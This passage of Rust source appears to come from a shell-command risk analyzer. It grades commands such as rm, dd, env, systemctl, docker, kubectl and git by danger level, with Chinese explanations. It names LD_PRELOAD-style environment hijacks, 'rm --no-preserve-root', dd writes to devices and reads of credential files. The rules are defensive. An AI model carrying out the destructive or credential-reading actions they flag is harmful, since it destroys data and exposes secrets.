fn env_cmd(args: &[Word], ctx: &Ctx, acc: &mut Acc) -> bool {
    let mut i = 0;
    let mut sets_env = false;
    while i < args.len() {
        let Some(a) = args[i].as_static() else { break };
        if a == "--" {
            i += 1;
            break;
        }
        if matches!(a, "-u" | "--unset" | "-C" | "--chdir") {
            i += 2;
            continue;
        }
        if matches!(a, "-S" | "--split-string") {
            if let Some(w) = args.get(i + 1) {
                let mut sub = Acc::new();
                shell_string(w, ctx, &mut sub);
                sub.disallow_priv_exemption();
                acc.merge(sub);
            }
            return false;
        }
        if a.starts_with('-') && a.len() > 1 {
            i += 1;
            continue;
        }
        if let Some((name, _)) = a.split_once('=')
            && !name.is_empty()
            && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
        {
            sets_env = true;
            const ENV_DANGEROUS: &[&str] = &[
                "PATH",
                "LD_PRELOAD",
                "LD_LIBRARY_PATH",
                "BASH_ENV",
                "ENV",
                "IFS",
                "DYLD_INSERT_LIBRARIES",
                "PROMPT_COMMAND",
            ];
            if ENV_DANGEROUS.contains(&name) {
                acc.dynamic(format!("env 修改 {name} 会改变命令的查找或加载方式"));
            }
            i += 1;
            continue;
        }
        break;
    }
    if i >= args.len() {
        acc.add(L1, C::SensitiveRead, "输出环境变量，可能含凭据");
        return false;
    }
    if sets_env {
        let mut sub = Acc::new();
        let fetch = analyze_argv(&args[i..], ctx, &mut sub);
        // 携带环境变量赋值时禁用提权规则 4 豁免，防止以 `sudo env KEY=VAL ...` 绕过 `sudo -E`。
        sub.disallow_priv_exemption();
        acc.merge(sub);
        return fetch;
    }
    analyze_argv(&args[i..], ctx, acc)
}

/// 删除目标的判定（rm / rmdir / shred / find -delete 共用）。
fn delete_targets(n: &str, targets: &[&Word], recursive: bool, acc: &mut Acc) {
    if targets.is_empty() {
        acc.add(L2, C::FileWrite, format!("{n} 删除文件"));
        return;
    }
    if recursive {
        acc.add(L3, C::RecursiveDelete, format!("{n} 递归删除"));
    }
    for t in targets {
        let class = t.as_static().map(classify);
        let p = t.as_static().map(short).unwrap_or_default();
        match (class, recursive) {
            (None, true) => {
                acc.add(
                    L4,
                    C::SystemPathDelete,
                    format!("{n} 递归删除的目标无法静态确定，可能是系统路径"),
                );
                acc.mark_partial();
                acc.add(L3, C::DynamicCode, "删除目标含变量或命令替换");
            }
            (None, false) => acc.dynamic(format!("{n} 删除目标无法静态确定")),
            (
                Some(PathClass::Root | PathClass::Critical | PathClass::Home | PathClass::Device),
                _,
            ) => acc.add(
                L4,
                C::SystemPathDelete,
                format!("{n} 删除系统或数据路径 {p}"),
            ),
            (Some(PathClass::Absolute | PathClass::Parent), true) => acc.add(
                L4,
                C::SystemPathDelete,
                format!("{n} 递归删除绝对路径或上级目录 {p}"),
            ),
            (Some(PathClass::Absolute | PathClass::Parent), false) => acc.add(
                L3,
                C::SystemPathDelete,
                format!("{n} 删除绝对路径或上级目录 {p}"),
            ),
            (Some(PathClass::Tmp | PathClass::Relative), true) => {}
            (Some(PathClass::Tmp | PathClass::Relative | PathClass::NullDevice), false) => {
                acc.add(L2, C::FileWrite, format!("{n} 删除文件 {p}"))
            }
            (Some(PathClass::NullDevice), true) => {}
        }
    }
}

fn rm_cmd(n: &str, args: &[Word], acc: &mut Acc) {
    let recursive = has_short(args, 'r', &["--recursive"]) || has_short(args, 'R', &[]);
    if has_flag(args, &["--no-preserve-root"]) {
        acc.add(
            L4,
            C::SystemPathDelete,
            "rm --no-preserve-root 允许删除根目录",
        );
    }
    let targets = positionals(args);
    let targets: Vec<&Word> = if n == "gio" {
        // gio trash / gio remove
        targets.into_iter().skip(1).collect()
    } else {
        targets
    };
    delete_targets(n, &targets, recursive, acc);
}

fn find_cmd(args: &[Word], ctx: &Ctx, acc: &mut Acc) {
    let mut starts: Vec<&Word> = Vec::new();
    let mut i = 0;
    while i < args.len() {
        match args[i].as_static() {
            Some(s) if s.starts_with('-') || s == "(" || s == "!" || s == "\\(" => break,
            _ => starts.push(&args[i]),
        }
        i += 1;
    }
    let dot = Word::Static(".".into());
    if starts.is_empty() {
        starts.push(&dot);
    }
    for s in &starts {
        record_read_target("find", s, acc);
    }
    let rest = &args[i..];
    let mut k = 0;
    while k < rest.len() {
        let a = rest[k].as_static().unwrap_or("");
        match a {
            "-delete" => delete_targets("find -delete", &starts, true, acc),
            "-exec" | "-execdir" | "-ok" | "-okdir" => {
                let mut inner = Vec::new();
                k += 1;
                while k < rest.len() {
                    let v = rest[k].as_static();
                    if matches!(v, Some(";" | "+")) {
                        break;
                    }
                    if v == Some("{}") {
                        let base = starts[0].as_static().unwrap_or("");
                        inner.push(match starts[0] {
                            Word::Static(_) => {
                                Word::Static(format!("{}/x", base.trim_end_matches('/')))
                            }
                            Word::Dynamic(r) => Word::Dynamic(r.clone()),
                        });
                    } else {
                        inner.push(rest[k].clone());
                    }
                    k += 1;
                }
                let mut sub = Acc::new();
                analyze_argv(&inner, ctx, &mut sub);
                sub.disallow_priv_exemption();
                acc.merge(sub);
            }
            "-fprint" | "-fprint0" | "-fprintf" | "-fls" => {
                if let Some(t) = rest.get(k + 1) {
                    redirect_write(t, acc);
                }
            }
            _ => {}
        }
        k += 1;
    }
}

fn dd_cmd(args: &[Word], acc: &mut Acc) {
    for a in args {
        match a {
            Word::Static(s) => {
                if let Some(t) = s.strip_prefix("of=") {
                    match classify(t) {
                        PathClass::Device => {
                            acc.add(L4, C::DiskDestroy, format!("dd 写入设备 {}", short(t)))
                        }
                        PathClass::NullDevice => {}
                        PathClass::Root | PathClass::Critical | PathClass::Home => {
                            acc.add(L3, C::FileWrite, format!("dd 覆盖系统路径 {}", short(t)))
                        }
                        _ => acc.add(L2, C::FileWrite, format!("dd 写入文件 {}", short(t))),
                    }
                } else if let Some(t) = s.strip_prefix("if=") {
                    match read_sensitivity(t) {
                        ReadSensitivity::Credential => acc.add_with_priv(
                            L1,
                            L3,
                            C::SensitiveRead,
                            format!("dd 读取凭据或私钥材料 {}", short(t)),
                        ),
                        ReadSensitivity::Sensitive => acc.add(
                            L1,
                            C::SensitiveRead,
                            format!("dd 读取设备或敏感文件 {}", short(t)),
                        ),
                        ReadSensitivity::Normal if has_glob(t) || escapes_parent(t) => {
                            acc.add_priv_only(
                                L2,
                                C::SensitiveRead,
                                format!("dd 输入路径含通配符或上级跳转 {}", short(t)),
                            );
                        }
                        ReadSensitivity::Normal => {}
                    }
                }
            }
            Word::Dynamic(raw) => {
                if raw.starts_with("of=") || raw.contains("of=") {
                    acc.mark_partial();
                    acc.add(L4, C::DiskDestroy, "dd 写入目标无法静态确定，按写设备处理");
                }
            }
        }
    }
}

fn systemctl(args: &[Word], acc: &mut Acc) {
    let i = skip_opts(
        args,
        &[
            "-H",
            "-M",
            "-p",
            "-t",
            "-s",
            "-n",
            "-o",
            "--host",
            "--machine",
            "--property",
            "--type",
            "--state",
            "--signal",
            "--root",
            "--lines",
            "--output",
            "--kill-who",
            "--kill-whom",
            "--what",
            "--job-mode",
        ],
    );
    let sub = args
        .get(i)
        .and_then(|w| w.as_static())
        .map(str::to_ascii_lowercase)
        .unwrap_or_default();
    let mut has_remote_or_broad = false;
    let mut idx = 0;
    let mut end_opts = false;
    while idx < args.len() {
        let Some(a) = args[idx].as_static() else {
            if !end_opts {
                has_remote_or_broad = true;
            }
            idx += 1;
            continue;
        };
        if !end_opts && a == "--" {
            end_opts = true;
            idx += 1;
            continue;
        }
        if !end_opts && a.starts_with('-') && a.len() > 1 {
            if a.starts_with("--") {
                if matches!(a, "--host" | "--machine" | "--root") {
                    has_remote_or_broad = true;
                    idx += 2;
                    continue;
                }
                if a.starts_with("--host=")
                    || a.starts_with("--machine=")
                    || a.starts_with("--root=")
                    || matches!(a, "--all" | "--force" | "--now")
                {
                    has_remote_or_broad = true;
                    idx += 1;
                    continue;
                }
                if matches!(
                    a,
                    "--property"
                        | "--type"
                        | "--state"
                        | "--signal"
                        | "--lines"
                        | "--output"
                        | "--kill-who"
                        | "--kill-whom"
                        | "--what"
                        | "--job-mode"
                ) {
                    idx += 2;
                    continue;
                }
                idx += 1;
                continue;
            }
            // 短选项组：支持 `-qf`/`-af` 组合与 `-Hprod`/`-Mbox` 粘连，遇其他带参短选项后停止扫描。
            let mut takes_next = false;
            let chars: Vec<char> = a[1..].chars().collect();
            for (ci, &ch) in chars.iter().enumerate() {
                match ch {
                    'H' | 'M' => {
                        has_remote_or_broad = true;
                        if ci + 1 == chars.len() {
                            takes_next = true;
                        }
                        break;
                    }
                    'a' | 'f' => {
                        has_remote_or_broad = true;
                    }
                    'p' | 't' | 's' | 'n' | 'o' => {
                        if ci + 1 == chars.len() {
                            takes_next = true;
                        }
                        break;
                    }
                    _ => {}
                }
            }
            idx += if takes_next { 2 } else { 1 };
            continue;
        }
        idx += 1;
    }
    match sub.as_str() {
        "" | "status" | "show" | "cat" | "list-units" | "list-unit-files" | "list-timers"
        | "list-sockets" | "list-jobs" | "list-dependencies" | "list-machines" | "is-active"
        | "is-enabled" | "is-failed" | "is-system-running" | "help" | "get-default"
        | "show-environment" => {}
        "kill" => acc.add(L3, C::ProcessKill, "systemctl kill 终止服务进程"),
        "start"
        | "stop"
        | "restart"
        | "reload"
        | "reload-or-restart"
        | "try-restart"
        | "try-reload-or-restart" => {
            let units = positionals(args.get(i + 1..).unwrap_or(&[]));
            let safe_app_units = !has_remote_or_broad
                && !units.is_empty()
                && units.iter().all(|u| {
                    u.as_static().is_some_and(|s| {
                        !s.contains('/') && !has_glob(s) && !is_critical_service(s)
                    })
                });
            if safe_app_units {
                acc.add_with_priv(
                    L3,
                    L3,
                    C::ServiceControl,
                    format!("systemctl {} 影响应用服务可用性", short(&sub)),
                );
            } else {
                acc.add(
                    L3,
                    C::ServiceControl,
                    format!("systemctl {} 影响关键系统服务或主机可用性", short(&sub)),
                );
            }
        }
        _ => acc.add(
            L3,
            C::ServiceControl,
            format!("systemctl {} 影响服务或系统可用性", short(&sub)),
        ),
    }
}

fn service_cmd(n: &str, args: &[Word], acc: &mut Acc) {
    if args.iter().any(|w| w.as_static().is_none()) {
        acc.dynamic(format!("{n} 参数无法静态确定"));
        return;
    }
    if args.len() == 1
        && matches!(
            args[0].as_static(),
            Some("--status-all" | "-l" | "--list" | "-h" | "--help" | "-V" | "--version")
        )
    {
        return;
    }
    let pos = positionals(args);
    let svc = pos.first().and_then(|w| w.as_static());
    let action = pos
        .get(1)
        .and_then(|w| w.as_static())
        .map(str::to_ascii_lowercase)
        .unwrap_or_default();
    if args.len() == 2 && pos.len() == 2 && action == "status" {
        return;
    }
    let recoverable = args.len() == 2
        && pos.len() == 2
        && matches!(
            action.as_str(),
            "start" | "stop" | "restart" | "reload" | "force-reload"
        )
        && svc.is_some_and(|s| !s.contains('/') && !has_glob(s) && !is_critical_service(s));
    if recoverable {
        acc.add_with_priv(
            L3,
            L3,
            C::ServiceControl,
            format!("{n} {action} 影响应用服务可用性"),
        );
    } else {
        acc.add(
            L3,
            C::ServiceControl,
            format!("{n} {action} 影响关键系统服务或主机可用性"),
        );
    }
}

fn service_like(n: &str, args: &[Word], acc: &mut Acc) {
    if args.iter().any(|w| w.as_static().is_none()) {
        acc.dynamic(format!("{n} 参数无法静态确定"));
        return;
    }
    let raw: Vec<&str> = args.iter().filter_map(Word::as_static).collect();
    match n {
        "nginx" => {
            if raw.is_empty() {
                acc.add(L3, C::ServiceControl, "nginx 启动服务进程");
                return;
            }
            // 严格区分大小写：`-t` 仅校验配置语法（L0），`-T` 输出完整配置（含敏感配置，L1；提权 L2）。
            let mut has_upper_t = false;
            let mut has_ro_flag = false;
            let mut has_signal = false;
            let mut signal_val: Option<&str> = None;
            let mut has_other = false;
            let mut k = 0;
            while k < raw.len() {
                let a = raw[k];
                match a {
                    "-t" | "-v" | "-V" | "-h" | "-?" => {
                        has_ro_flag = true;
                        k += 1;
                    }
                    "-q" => {
                        k += 1;
                    }
                    "-T" => {
                        has_upper_t = true;
                        k += 1;
                    }
                    "-c" | "-p" => {
                        if k + 1 >= raw.len() {
                            has_other = true;
                            break;
                        }
                        if a == "-c" && read_sensitivity(raw[k + 1]) == ReadSensitivity::Credential
                        {
                            acc.add_with_priv(
                                L1,
                                L3,
                                C::SensitiveRead,
                                format!("nginx -c 读取凭据或私钥文件 {}", short(raw[k + 1])),
                            );
                        }
                        k += 2;
                    }
                    "-s" => {
                        has_signal = true;
                        signal_val = raw.get(k + 1).copied();
                        if signal_val.is_none() {
                            has_other = true;
                            break;
                        }
                        k += 2;
                    }
                    s if s.starts_with('-') && !s.starts_with("--") && s.len() > 2 => {
                        for ch in s[1..].chars() {
                            match ch {
                                'T' => has_upper_t = true,
                                't' | 'v' | 'V' | 'h' | '?' => has_ro_flag = true,
                                'q' => {}
                                _ => has_other = true,
                            }
                        }
                        k += 1;
                    }
                    _ => {
                        has_other = true;
                        k += 1;
                    }
                }
            }
            if !has_other && !has_signal && has_upper_t {
                acc.add(
                    L1,
                    C::SensitiveRead,
                    "nginx -T 输出完整配置（可能含敏感配置信息）",
                );
            } else if !has_other && !has_signal && has_ro_flag {
                // nginx -t / -v / -V / -h：纯只读校验或版本查询（L0；提权 L1）。
            } else if !has_other
                && has_signal
                && signal_val.is_some_and(|s| matches!(s, "reload" | "reopen" | "stop" | "quit"))
            {
                acc.add_with_priv(
                    L3,
                    L3,
                    C::ServiceControl,
                    format!("nginx -s {} 控制应用服务", signal_val.unwrap_or("")),
                );
            } else {
                acc.add(L3, C::ServiceControl, "nginx 影响服务可用性");
            }
        }
        "apachectl" | "httpd" => {
            if raw.is_empty() {
                acc.add(L3, C::ServiceControl, format!("{n} 启动服务进程"));
                return;
            }
            let ro = raw.iter().all(|s| {
                matches!(
                    *s,
                    "-t" | "-v" | "-V" | "-h" | "-l" | "-M" | "configtest" | "status"
                )
            });
            if ro {
                return;
            }
            let recoverable = (raw.len() == 1
                && matches!(
                    raw[0],
                    "start" | "stop" | "restart" | "reload" | "graceful" | "graceful-stop"
                ))
                || (raw.len() == 2
                    && raw[0] == "-k"
                    && matches!(
                        raw[1],
                        "start" | "stop" | "restart" | "graceful" | "graceful-stop"
                    ));
            if recoverable {
                acc.add_with_priv(L3, L3, C::ServiceControl, format!("{n} 控制应用服务"));
            } else {
                acc.add(L3, C::ServiceControl, format!("{n} 影响服务或主机可用性"));
            }
        }
        "supervisorctl" => {
            let sub = raw
                .first()
                .map(|s| s.to_ascii_lowercase())
                .unwrap_or_default();
            if matches!(
                sub.as_str(),
                "status" | "avail" | "pid" | "version" | "help"
            ) {
                return;
            }
            let targets = raw.get(1..).unwrap_or(&[]);
            let recoverable = matches!(sub.as_str(), "start" | "stop" | "restart" | "reload")
                && !targets.is_empty()
                && targets
                    .iter()
                    .all(|t| !t.eq_ignore_ascii_case("all") && !has_glob(t));
            if recoverable {
                acc.add_with_priv(
                    L3,
                    L3,
                    C::ServiceControl,
                    format!("supervisorctl {sub} 控制应用进程"),
                );
            } else {
                acc.add(L3, C::ServiceControl, "supervisorctl 影响服务可用性");
            }
        }
        "launchctl" | "initctl" => {
            let ro = raw.first().is_some_and(|s| {
                matches!(
                    s.to_ascii_lowercase().as_str(),
                    "list" | "print" | "status" | "avail" | "version" | "help" | "blame"
                )
            });
            if !ro {
                acc.add(L3, C::ServiceControl, format!("{n} 影响服务或主机可用性"));
            }
        }
        "pg_ctl" => {
            let mut sub_cmd: Option<String> = None;
            let mut extra_pos = false;
            let mut k = 0;
            while k < raw.len() {
                let a = raw[k];
                if matches!(a, "-D" | "-l" | "-o" | "-p" | "-t" | "-m" | "-U" | "-P") {
                    k += 2;
                } else if a.starts_with('-') {
                    k += 1;
                } else if sub_cmd.is_none() {
                    sub_cmd = Some(a.to_ascii_lowercase());
                    k += 1;
                } else {
                    extra_pos = true;
                    k += 1;
                }
            }
            if !(sub_cmd.as_deref() == Some("status") && !extra_pos) {
                acc.add(L3, C::ServiceControl, "pg_ctl 影响数据库服务可用性");
            }
        }
        _ => acc.add(L3, C::ServiceControl, format!("{n} 影响服务或主机可用性")),
    }
}

fn kill_cmd(args: &[Word], acc: &mut Acc) {
    if args
        .first()
        .and_then(Word::as_static)
        .is_some_and(|a| matches!(a, "-l" | "-L" | "--list" | "--table"))
        && args.len() <= 2
        && args.iter().all(|w| w.as_static().is_some())
    {
        return;
    }
    if is_safe_normal_kill(args) {
        acc.add_with_priv(L3, L3, C::ProcessKill, "kill 终止普通业务进程");
    } else {
        acc.add(
            L3,
            C::ProcessKill,
            "kill 终止关键系统进程、进程组或不确定目标",
        );
    }
}

fn docker(n: &str, args: &[Word], acc: &mut Acc) {
    let i = skip_opts(
        args,
        &[
            "-H",
            "--host",
            "-c",
            "--context",
            "--config",
            "-l",
            "--log-level",
        ],
    );
    let rest = &args[i.min(args.len())..];
    let mut words = rest
        .iter()
        .filter_map(Word::as_static)
        .map(str::to_ascii_lowercase);
    let mut sub = words.next().unwrap_or_default();
    if sub == "compose" {
        compose(&rest[1..], acc);
        return;
    }
    let group = sub.clone();
    if matches!(
        group.as_str(),
        "container"
            | "image"
            | "volume"
            | "network"
            | "system"
            | "builder"
            | "buildx"
            | "plugin"
            | "secret"
            | "config"
            | "service"
            | "stack"
            | "node"
    ) {
        sub = positionals(&rest[1..])
            .first()
            .and_then(|w| w.as_static())
            .map(str::to_ascii_lowercase)
            .unwrap_or_default();
    }
    let volumes = has_flag(rest, &["--volumes", "-v"]);
    match (group.as_str(), sub.as_str()) {
        (
            _,
            "" | "ps" | "images" | "logs" | "inspect" | "stats" | "top" | "version" | "info"
            | "history" | "port" | "diff" | "events" | "search" | "ls" | "list" | "df",
        ) => {}
        ("volume", "rm" | "remove" | "prune") => {
            acc.add(L4, C::SystemPathDelete, format!("{n} 删除数据卷"))
        }
        ("system", "prune") if volumes => acc.add(
            L4,
            C::SystemPathDelete,
            format!("{n} system prune 连同数据卷一起清理"),
        ),
        (_, "rm" | "rmi" | "remove" | "prune") => {
            acc.add(L3, C::RecursiveDelete, format!("{n} 删除容器、镜像或网络"))
        }
        (_, "kill") => acc.add(L3, C::ProcessKill, format!("{n} kill 终止容器")),
        (
            _,
            "start" | "stop" | "restart" | "pause" | "unpause" | "update" | "rename" | "scale"
            | "rollback" | "drain",
        ) => acc.add(
            L3,
            C::ServiceControl,
            format!("{n} {} 影响服务可用性", short(&sub)),
        ),
        (_, "run" | "exec" | "attach" | "create" | "debug") => acc.add(
            L3,
            C::DynamicCode,
            format!("{n} {} 在容器内执行任意命令", short(&sub)),
        ),
        _ => acc.add(
            L2,
            C::FileWrite,
            format!("{n} {} 修改本地镜像或容器状态", short(&sub)),
        ),
    }
}

fn compose(args: &[Word], acc: &mut Acc) {
    let i = skip_opts(
        args,
        &[
            "-f",
            "--file",
            "-p",
            "--project-name",
            "--env-file",
            "--profile",
            "--project-directory",
        ],
    );
    let rest = &args[i.min(args.len())..];
    let sub = rest
        .first()
        .and_then(|w| w.as_static())
        .map(str::to_ascii_lowercase)
        .unwrap_or_default();
    match sub.as_str() {
        "" | "ps" | "logs" | "config" | "ls" | "images" | "top" | "version" | "port" | "events" => {
        }
        "down" if has_flag(rest, &["-v", "--volumes"]) => {
            acc.add(L4, C::SystemPathDelete, "compose down -v 删除数据卷")
        }
        "rm" => acc.add(L3, C::RecursiveDelete, "compose rm 删除容器"),
        "kill" => acc.add(L3, C::ProcessKill, "compose kill 终止容器"),
        "exec" | "run" => acc.add(L3, C::DynamicCode, "compose 在容器内执行任意命令"),
        _ => acc.add(
            L3,
            C::ServiceControl,
            format!("compose {} 影响服务可用性", short(&sub)),
        ),
    }
}

fn kubectl(n: &str, args: &[Word], acc: &mut Acc) {
    let i = skip_opts(
        args,
        &[
            "-n",
            "--namespace",
            "--context",
            "--kubeconfig",
            "--cluster",
            "--user",
            "-s",
            "--server",
            "-l",
            "-o",
            "-c",
            "-f",
        ],
    );
    let sub = args
        .get(i)
        .and_then(|w| w.as_static())
        .map(str::to_ascii_lowercase)
        .unwrap_or_default();
    let rest = &args[i.min(args.len())..];
    match sub.as_str() {
        "" | "get" | "describe" | "logs" | "top" | "explain" | "version" | "api-resources"
        | "api-versions" | "cluster-info" | "config" | "auth" | "diff" | "wait" | "events" => {}
        "delete" => {
            let broad = has_flag(rest, &["--all", "-A", "--all-namespaces"])
                || rest.iter().filter_map(Word::as_static).any(|a| {
                    matches!(
                        a,
                        "ns" | "namespace"
                            | "namespaces"
                            | "pv"
                            | "pvc"
                            | "persistentvolume"
                            | "persistentvolumeclaim"
                    )
                });
            if broad {
                acc.add(
                    L4,
                    C::SystemPathDelete,
                    format!("{n} delete 删除命名空间、存储卷或全部资源"),
                );
            } else {
                acc.add(L3, C::RecursiveDelete, format!("{n} delete 删除集群资源"));
            }
        }
        "exec" | "run" | "attach" | "debug" | "cp" | "port-forward" | "proxy" => acc.add(
            L3,
            C::DynamicCode,
            format!("{n} {} 在集群内执行或转发", short(&sub)),
        ),
        _ => acc.add(
            L3,
            C::ServiceControl,
            format!("{n} {} 变更集群状态", short(&sub)),
        ),
    }
}

fn git_cmd(args: &[Word], acc: &mut Acc) {
    let i = skip_opts(
        args,
        &["-C", "-c", "--git-dir", "--work-tree", "--namespace"],
    );
    let rest = &args[i.min(args.len())..];
    let sub = rest
        .first()
        .and_then(|w| w.as_static())
        .map(str::to_ascii_lowercase)
        .unwrap_or_default();
    let tail = rest.get(1..).unwrap_or(&[]);
    let destructive = match sub.as_str() {
        "clean" => true,
        "reset" => has_flag(tail, &["--hard", "--merge", "--keep"]),
        "checkout" | "restore" => {
            has_flag(tail, &["--", ".", "-f", "--force", "--worktree"]) || sub == "restore"
        }
        "push" => {
            has_short(
                tail,
                'f',
                &[
                    "--force",
                    "--force-with-lease",
                    "--mirror",
                    "--delete",
                    "--prune",
                ],
            ) || has_short(tail, 'd', &[])
                || tail
                    .iter()
                    .filter_map(Word::as_static)
                    .any(|a| a.starts_with('+') || a.starts_with(':'))
        }
        "branch" => has_short(tail, 'D', &[]) || has_flag(tail, &["--delete", "-d"]),
        "stash" => tail
            .first()
            .and_then(|w| w.as_static())
            .is_some_and(|s| matches!(s, "clear" | "drop")),
        "filter-branch" | "filter-repo" | "gc" | "prune" | "reflog" => {
            sub != "reflog" || has_flag(tail, &["expire", "delete"])
        }
        _ => false,
    };
    if destructive {
        acc.add(
            L3,
            C::RecursiveDelete,
            format!("git {} 可能丢弃工作区或远端历史", short(&sub)),
        );
        return;
    }
    let ro = match sub.as_str() {
        "" | "status" | "log" | "diff" | "show" | "blame" | "grep" | "ls-files" | "ls-tree"
        | "ls-remote" | "rev-parse" | "rev-list" | "describe" | "shortlog" | "reflog"
        | "cat-file" | "version" | "help" | "whatchanged" | "show-ref" | "for-each-ref"
        | "name-rev" | "merge-base" | "count-objects" | "fsck" | "verify-commit" => true,
        "branch" | "tag" | "remote" | "stash" => tail.iter().all(|a| {
            matches!(
                a.as_static(),
                Some(
                    "-a" | "-r"
                        | "-v"
                        | "-vv"
                        | "--list"
                        | "-l"
                        | "list"
                        | "show"
                        | "--all"
                        | "--show-current"
                )
            )
        }),
        "config" => has_flag(
            tail,
            &["--get", "--list", "-l", "--get-all", "--get-regexp"],
        ),
        _ => false,
    };
    if !ro {
        acc.add(
            L2,
            C::FileWrite,
            format!("git {} 修改仓库或工作区", short(&sub)),
        );
    }
}

fn perm_cmd(n: &str, args: &[Word], acc: &mut Acc) {
    let recursive = has_short(args, 'R', &["--recursive"]);
    let pos = positionals(args);
    // 第一个位置参数是模式 / 属主（--reference 形式除外）。
    let skip = usize::from(
        !args
            .iter()
            .filter_map(Word::as_static)
            .any(|a| a.starts_with("--reference")),
    );
    let targets = pos.get(skip..).unwrap_or(&[]);
    acc.add(L2, C::FileWrite, format!("{n} 修改文件权限或属性"));
    for t in targets {
        match t.as_static().map(classify) {
            None => {
                if recursive {
                    acc.mark_partial();
                    acc.add(
                        L4,
                        C::FileWrite,
                        format!("{n} -R 目标无法静态确定，可能是系统路径"),
                    );
                } else {
                    acc.dynamic(format!("{n} 目标无法静态确定"));
                }
            }
            Some(PathClass::Root | PathClass::Critical | PathClass::Home | PathClass::Device) => {
                let lvl = if recursive { L4 } else { L3 };
                acc.add(
                    lvl,
                    C::FileWrite,
                    format!("{n} 修改系统路径权限 {}", short(t.raw())),
                );
            }
            Some(PathClass::Absolute | PathClass::Parent) if recursive => {
                acc.add(
                    L3,
                    C::FileWrite,
                    format!("{n} 递归修改绝对路径权限 {}", short(t.raw())),
                );
            }
            _ => {}
        }
    }
}

fn write_cmd(n: &str, args: &[Word], acc: &mut Acc) {
    acc.add(L2, C::FileWrite, format!("{n} 写入或修改文件"));
    if n == "rsync"
        && args
            .iter()
            .filter_map(Word::as_static)
            .any(|a| a.starts_with("--delete") || a == "--remove-source-files")
    {
        acc.add(L3, C::RecursiveDelete, "rsync --delete 删除目标端多余文件");
    }
    for t in positionals(args) {
        match t.as_static() {
            None => acc.dynamic(format!("{n} 的路径参数无法静态确定")),
            Some(p) => {
                // scp / rsync 的远端路径（host:path）不按本地路径判定。
                if matches!(n, "scp" | "rsync" | "sftp") && p.contains(':') && !p.starts_with('/') {
                    continue;
                }
                match classify(p) {
                    PathClass::Device => {
                        acc.add(L4, C::DiskDestroy, format!("{n} 写入设备 {}", short(p)))
                    }
                    PathClass::Root | PathClass::Critical | PathClass::Home => acc.add(
                        L3,
                        C::FileWrite,
                        format!("{n} 写入或移动系统路径 {}", short(p)),
                    ),
                    _ => {
                        if is_sensitive_read(p) {
                            acc.add(
                                L1,
                                C::SensitiveRead,
                                format!("{n} 读取敏感文件 {}", short(p)),
                            );
                        }
                    }
                }
            }
        }
    }
}

fn record_read_target(n: &str, target: &Word, acc: &mut Acc) {
    match target.as_static() {
        Some(p) => match read_sensitivity(p) {
            ReadSensitivity::Credential => acc.add_with_priv(
                L1,
                L3,
                C::SensitiveRead,
                format!("{n} 读取凭据或私钥材料 {}", short(p)),
            ),
            ReadSensitivity::Sensitive => acc.add(
                L1,
                C::SensitiveRead,
                format!("{n} 读取敏感目录或文件 {}", short(p)),
            ),
            ReadSensitivity::Normal if has_glob(p) || escapes_parent(p) => {
                acc.add_priv_only(
                    L2,
                    C::SensitiveRead,
                    format!("{n} 读取的路径含通配符或上级跳转 {}", short(p)),
                );
            }
            ReadSensitivity::Normal => {}
        },
        None => acc.add_with_priv(
            L1,
            L2,
            C::SensitiveRead,
            format!("{n} 读取的路径无法静态确定"),
        ),
    }
}

fn read_paths(n: &str, args: &[Word], acc: &mut Acc) {
    let is_grep_or_sed = matches!(
        n,
        "grep" | "egrep" | "fgrep" | "rg" | "ag" | "ack" | "zgrep" | "sed" | "gsed"
    );
    let is_jq_or_yq = matches!(n, "jq" | "yq");
    // 对首位置参数为模式/脚本/过滤表达式的命令，跳过模式参数本身以免正则中的 `*`/`[` 误报通配路径。
    let has_explicit_expr = if is_grep_or_sed || is_jq_or_yq {
        args.iter().filter_map(Word::as_static).any(|s| {
            if s.starts_with("--") {
                if is_grep_or_sed {
                    s == "--regexp"
                        || s.starts_with("--regexp=")
                        || s == "--expression"
                        || s.starts_with("--expression=")
                        || s == "--file"
                        || s.starts_with("--file=")
                } else {
                    s == "--from-file" || s.starts_with("--from-file=")
                }
            } else if s.starts_with('-') && s.len() > 1 {
                for ch in s[1..].chars() {
                    if ch == 'f' {
                        return true;
                    }
                    if is_grep_or_sed && ch == 'e' {
                        return true;
                    }
                    if is_grep_or_sed && matches!(ch, 'm' | 'A' | 'B' | 'C' | 'd' | 'D') {
                        return false;
                    }
                }
                false
            } else {
                false
            }
        })
    } else {
        true
    };
    let pattern_first = !has_explicit_expr && (is_grep_or_sed || is_jq_or_yq);
    let mut skipped_pattern = false;
    let mut end_opts = false;
    let mut i = 0;
    while i < args.len() {
        let a = &args[i];
        if !end_opts && let Some(s) = a.as_static() {
            if s == "--" {
                end_opts = true;
                i += 1;
                continue;
            }
            if s.len() > 1 && s.starts_with('-') {
                if s.starts_with("--") {
                    // `--file=<path>` / `--from-file=<path>` 粘连路径参数同样须校验敏感度。
                    if let Some(p) = s
                        .strip_prefix("--file=")
                        .or_else(|| s.strip_prefix("--from-file="))
                    {
                        record_read_target(n, &Word::Static(p.to_string()), acc);
                        i += 1;
                        continue;
                    }
                    if (is_grep_or_sed && s == "--file") || (is_jq_or_yq && s == "--from-file") {
                        if let Some(target) = args.get(i + 1) {
                            record_read_target(n, target, acc);
                        }
                        i += 2;
                        continue;
                    }
                    if is_grep_or_sed
                        && matches!(
                            s,
                            "--regexp"
                                | "--expression"
                                | "--max-count"
                                | "--after-context"
                                | "--before-context"
                                | "--context"
                                | "--include"
                                | "--exclude"
                                | "--exclude-dir"
                                | "--label"
                        )
                    {
                        i += 2;
                        continue;
                    }
                    i += 1;
                    continue;
                }
                if is_grep_or_sed || is_jq_or_yq {
                    let mut takes_next_non_path = false;
                    let mut takes_next_file = false;
                    let body = &s[1..];
                    for (byte_idx, ch) in body.char_indices() {
                        match ch {
                            'e' if is_grep_or_sed => {
                                // `-e` 后粘连内容为正则/脚本模式，停止扫描避免把模式内字符误判为 `-f`。
                                if byte_idx + ch.len_utf8() == body.len() {
                                    takes_next_non_path = true;
                                }
                                break;
                            }
                            'f' => {
                                let rest = &body[byte_idx + ch.len_utf8()..];
                                if rest.is_empty() {
                                    takes_next_file = true;
                                } else {
                                    record_read_target(n, &Word::Static(rest.to_string()), acc);
                                }
                                break;
                            }
                            'm' | 'A' | 'B' | 'C' | 'd' | 'D' if is_grep_or_sed => {
                                if byte_idx + ch.len_utf8() == body.len() {
                                    takes_next_non_path = true;
                                }
                                break;
                            }
                            _ => {}
                        }
                    }
                    if takes_next_file {
                        if let Some(target) = args.get(i + 1) {
                            record_read_target(n, target, acc);
                        }
                        i += 2;
